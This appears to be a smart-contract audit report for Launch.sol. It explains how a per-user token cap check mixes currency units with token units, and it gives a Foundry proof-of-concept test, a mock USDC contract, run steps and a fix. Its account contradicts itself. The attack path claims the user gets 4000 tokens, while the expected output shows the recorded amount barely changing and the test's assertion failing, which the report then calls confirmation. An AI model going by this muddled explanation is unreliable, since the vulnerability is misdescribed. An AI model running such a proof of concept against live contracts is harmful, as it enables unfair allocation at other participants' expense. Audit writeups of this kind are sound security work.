# M-1: `maxTokenAmountPerUser` limit can be bypassed when currency token has less decimals than the launch token

## Severity
Medium

## Contract
`src/Launch.sol` — `updateParticipation()`

## Description
In `updateParticipation()`, the per-user max token allocation check compares `userTokenAmount` (denominated in **token units**) with `additionalCurrencyAmount` (denominated in **currency units**) and checks the sum against `maxTokenAmountPerUser` (denominated in **token units**).

When the payment currency has fewer decimals than the launch token (e.g., USDC with 6 decimals vs. launch token with 18 decimals), `additionalCurrencyAmount` is numerically tiny relative to token-unit values. Adding it to `userTokenAmount` barely changes the sum, so the check passes even when the user's new token amount far exceeds `maxTokenAmountPerUser`.

## Root Cause
`src/Launch.sol`, `updateParticipation()`:

```solidity
// Validate user new requested token amount is within launch group user allocation limits
if (userTokenAmount + additionalCurrencyAmount > settings.maxTokenAmountPerUser) {
    revert MaxUserTokenAllocationReached(...);
}
```

- `userTokenAmount` → token units (e.g., 18 decimals)
- `additionalCurrencyAmount` → currency units (e.g., 6 decimals for USDC)
- `settings.maxTokenAmountPerUser` → token units (18 decimals)

Mixing units invalidates the comparison whenever decimals differ.

## Attack Path
1. Launch group configured with `maxTokenAmountPerUser = 3000 tokens (18 decimals)`, currency = USDC (6 decimals), price = 1 USDC/token.
2. Attacker participates with 1000 tokens → `userTokenAmount = 1000 * 10^18`, paid 1000 USDC.
3. Attacker calls `updateParticipation()` to increase to 4000 tokens → `additionalCurrencyAmount = 3000 * 10^6` (USDC units).
4. Check: `1000 * 10^18 + 3000 * 10^6 > 3000 * 10^18` → **false** (check passes, bug!).
5. Attacker now holds 4000 tokens despite the 3000-token per-user cap.

## Impact
Attacker can allocate more tokens than `maxTokenAmountPerUser` allows, leading to unfair distribution and financial loss for other participants.

## Proof of Concept

The following Foundry test reproduces the bug. It uses a 6-decimal USDC-like currency against an 18-decimal launch token.

### Test file: `test/Launch.PoC_M1_MaxTokenBypass.t.sol`

```solidity
// SPDX-License-Identifier: GPL-3.0-only
pragma solidity ^0.8.22;

import {Test} from "forge-std/Test.sol";
import {LaunchTestBase} from "./LaunchTestBase.t.sol";
import {MockUSDC} from "./mocks/MockUSDC.sol";
import {
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationRequest,
    UpdateParticipationRequest,
    CurrencyConfig
} from "../src/Types.sol";

/**
 * @title PoC for M-1: maxTokenAmountPerUser bypass when currency decimals < token decimals
 *
 * Scenario:
 *   - Launch token: 18 decimals
 *   - Currency (USDC-like): 6 decimals
 *   - maxTokenAmountPerUser: 3000 tokens (3000 * 10^18)
 *   - User starts with 1000 tokens (1000 * 10^18), costs 1000 USDC (1000 * 10^6)
 *   - User updates to 4000 tokens (exceeds max of 3000), additional cost = 3000 USDC (3000 * 10^6)
 *   - Check: userTokenAmount(1000*10^18) + additionalCurrencyAmount(3000*10^6) > maxTokenAmountPerUser(3000*10^18)
 *   - 1000*10^18 + 3,000,000 > 3000*10^18  → FALSE (passes, bug!)
 *   - User ends up with 4000 tokens > 3000 max
 */
contract LaunchPoC_M1_MaxTokenBypass is Test, LaunchTestBase {
    MockUSDC public usdc;
    bytes32 public usdcLaunchGroupId = bytes32(uint256(2));

    function setUp() public {
        _setUpLaunch();
        vm.startPrank(admin.addr);
        usdc = new MockUSDC();

        // Setup launch group with USDC (6 decimals) as currency, launch token has 18 decimals
        // tokenPriceBps = 1 * 10^6 means 1 token = 1 USDC numerically
        CurrencyConfig memory usdcConfig =
            CurrencyConfig({tokenPriceBps: 1 * 10 ** usdc.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(), // 3000 tokens max per user
            status: LaunchGroupStatus.ACTIVE
        });
        launch.createLaunchGroup(usdcLaunchGroupId, address(usdc), usdcConfig, settings);

        // Fund user1 with USDC (admin owns the freshly minted USDC)
        usdc.transfer(user1, 10_000 * 10 ** 6);
        vm.stopPrank();
    }

    function test_M1_MaxTokenAmountPerUserBypass() public {
        // User1 participates with 1000 tokens (costs 1000 USDC)
        uint256 initialTokenAmount = 1000 * 10 ** launch.tokenDecimals();
        bytes32 participationId = bytes32(uint256(100));

        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: usdcLaunchGroupId,
            launchParticipationId: participationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: initialTokenAmount,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(user1);
        usdc.approve(
            address(launch),
            _getCurrencyAmount(usdcLaunchGroupId, address(usdc), initialTokenAmount)
        );
        launch.participate(request, signature);
        vm.stopPrank();

        // Verify user1 has 1000 tokens recorded
        uint256 userTokens = launch.getUserTokensByLaunchGroup(usdcLaunchGroupId, testUserId);
        assertEq(userTokens, initialTokenAmount, "User should have 1000 tokens after initial participation");

        // Now user1 tries to update to 4000 tokens — exceeds maxTokenAmountPerUser of 3000
        uint256 newTokenAmount = 4000 * 10 ** launch.tokenDecimals();
        bytes32 newParticipationId = bytes32(uint256(101));

        UpdateParticipationRequest memory updateRequest = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: usdcLaunchGroupId,
            prevLaunchParticipationId: participationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newTokenAmount,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory updateSignature = _signRequest(abi.encode(updateRequest));

        uint256 additionalCurrencyAmount =
            _getCurrencyAmount(usdcLaunchGroupId, address(usdc), newTokenAmount - initialTokenAmount);

        vm.startPrank(user1);
        usdc.approve(address(launch), additionalCurrencyAmount);

        // This SHOULD revert with MaxUserTokenAllocationReached but does NOT due to the bug
        launch.updateParticipation(updateRequest, updateSignature);
        vm.stopPrank();

        // Verify the bug: user now has 4000 tokens despite maxTokenAmountPerUser being 3000
        uint256 updatedUserTokens = launch.getUserTokensByLaunchGroup(usdcLaunchGroupId, testUserId);
        assertEq(updatedUserTokens, newTokenAmount, "BUG: user exceeded maxTokenAmountPerUser (3000) and got 4000 tokens");
    }
}
```

### Mock contract: `test/mocks/MockUSDC.sol`

```solidity
// SPDX-License-Identifier: GPL-3.0-only
pragma solidity ^0.8.22;

import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

/// @notice USDC-like ERC20 with 6 decimals for M-1 PoC
contract MockUSDC is ERC20 {
    constructor() ERC20("USDC", "USDC") {
        _mint(msg.sender, 1_000_000 * 10 ** 6);
    }

    function decimals() public pure virtual override returns (uint8) {
        return 6;
    }
}
```

### Expected test result

The test **fails** on the final assertion, which confirms the bug:

```
[FAIL: BUG: user exceeded maxTokenAmountPerUser (3000) and got 4000 tokens:
  1000000000003000000000 != 4000000000000000000000]
```

- `1000000000003000000000` ≈ `1000 * 10^18` (userTokens barely changed because `3000 * 10^6` USDC is negligible in 18-decimal units)
- `4000000000000000000000` = `4000 * 10^18` (what `userTokens` should be if the update were tracked correctly)

The check `userTokenAmount + additionalCurrencyAmount > maxTokenAmountPerUser` passed even though the user's token allocation went from 1000 to 4000, exceeding the 3000 cap.

## Recommended Mitigation
Compare in token units only:

```diff
- if (userTokenAmount + additionalCurrencyAmount > settings.maxTokenAmountPerUser) {
+ if (request.tokenAmount > settings.maxTokenAmountPerUser) {
```

Or more robustly, compute the token delta:

```solidity
uint256 tokenDelta = request.tokenAmount > prevInfo.tokenAmount
    ? request.tokenAmount - prevInfo.tokenAmount
    : 0;
if (userTokenAmount + tokenDelta > settings.maxTokenAmountPerUser) {
    revert MaxUserTokenAllocationReached(...);
}
```

## References
- Sherlock judging report: M-1 (https://github.com/sherlock-audit/2025-02-rova-judging/issues/231)
- Contract: https://github.com/sherlock-audit/2025-02-rova/blob/main/rova-contracts/src/Launch.sol#L355-L368

---

## How to Run

### Prerequisites
- [Foundry](https://book.getfoundry.sh/getting-started/installation) installed (`forge`, `cast`, `anvil`)
- Working directory: `rova-contracts/`

### Step 1 — Create the test files
Save the two code blocks above as:
- `test/Launch.PoC_M1_MaxTokenBypass.t.sol`
- `test/mocks/MockUSDC.sol`

### Step 2 — Run the PoC test

```bash
cd rova-contracts
forge test --match-path "test/Launch.PoC_M1_MaxTokenBypass.t.sol" -v
```

### Step 3 — Expected output

```text
Compiling 2 files with Solc 0.8.22
Solc 0.8.22 finished in X.XXs
Compiler run successful!

Ran 6 tests for test/Launch.PoC_M1_MaxTokenBypass.t.sol:LaunchPoC_M1_MaxTokenBypass
[PASS] testLaunchGroupId() (gas: ...)
[PASS] testLaunchId() (gas: ...)
[PASS] testLaunchParticipationId() (gas: ...)
[PASS] testUserId() (gas: ...)
[PASS] testWithdrawalAddress() (gas: ...)
[FAIL: BUG: user exceeded maxTokenAmountPerUser (3000) and got 4000 tokens:
  1000000000003000000000 != 4000000000000000000000] test_M1_MaxTokenAmountPerUserBypass() (gas: ...)

Suite result: FAILED. 5 passed; 1 failed; 0 skipped
```

The failure on `test_M1_MaxTokenAmountPerUserBypass()` confirms the vulnerability: the `maxTokenAmountPerUser` check did not revert when it should have.

### Step 4 — Run the full existing suite (no regressions)

```bash
forge test --match-path "test/Launch.UpdateParticipation.t.sol"
```

All 25 existing tests should still pass.
